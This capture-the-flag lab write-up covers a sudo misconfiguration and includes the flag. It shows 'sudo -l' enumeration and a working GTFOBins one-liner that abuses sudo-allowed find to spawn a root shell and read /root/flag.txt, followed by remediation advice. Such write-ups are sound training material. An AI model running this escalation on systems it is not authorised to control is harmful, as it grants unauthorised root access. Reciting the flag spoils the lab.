# Writeup — Lab 03: Sudo Misconfiguration

- **Category:** Privilege Escalation  ·  **Difficulty:** Easy  ·  **Points:** 100
- **Flag:** `NEXIS{sud0_f1nd_gtf0b1ns}`

## Scenario
The student starts as the low-privilege user `student`. The flag is in
`/root/flag.txt`, which only root can read.

## 1. Enumeration
List what may be run with elevated privileges:
```bash
sudo -l
```
Output:
```
(root) NOPASSWD: /usr/bin/find
```
`find` can be run as root without a password.

## 2. Exploitation (GTFOBins)
`find` can execute arbitrary commands via `-exec`, giving a root shell:
```bash
sudo find . -maxdepth 0 -exec /bin/sh \;
# now root
cat /root/flag.txt
```

## 3. Flag
```
NEXIS{sud0_f1nd_gtf0b1ns}
```

## 4. Why it worked
Granting `sudo` on a binary that can spawn a shell or execute commands (`find`,
`vim`, `awk`, `less`, ...) is equivalent to granting full root.

## 5. Remediation
- Never give `sudo` on binaries with command-execution features.
- Scope sudo rules to specific, non-interactive commands and arguments.
- Audit `sudo -l` capabilities regularly.

## References
- GTFOBins — find: https://gtfobins.github.io/gtfobins/find/
- TryHackMe — Linux PrivEsc: https://tryhackme.com/room/linuxprivesc
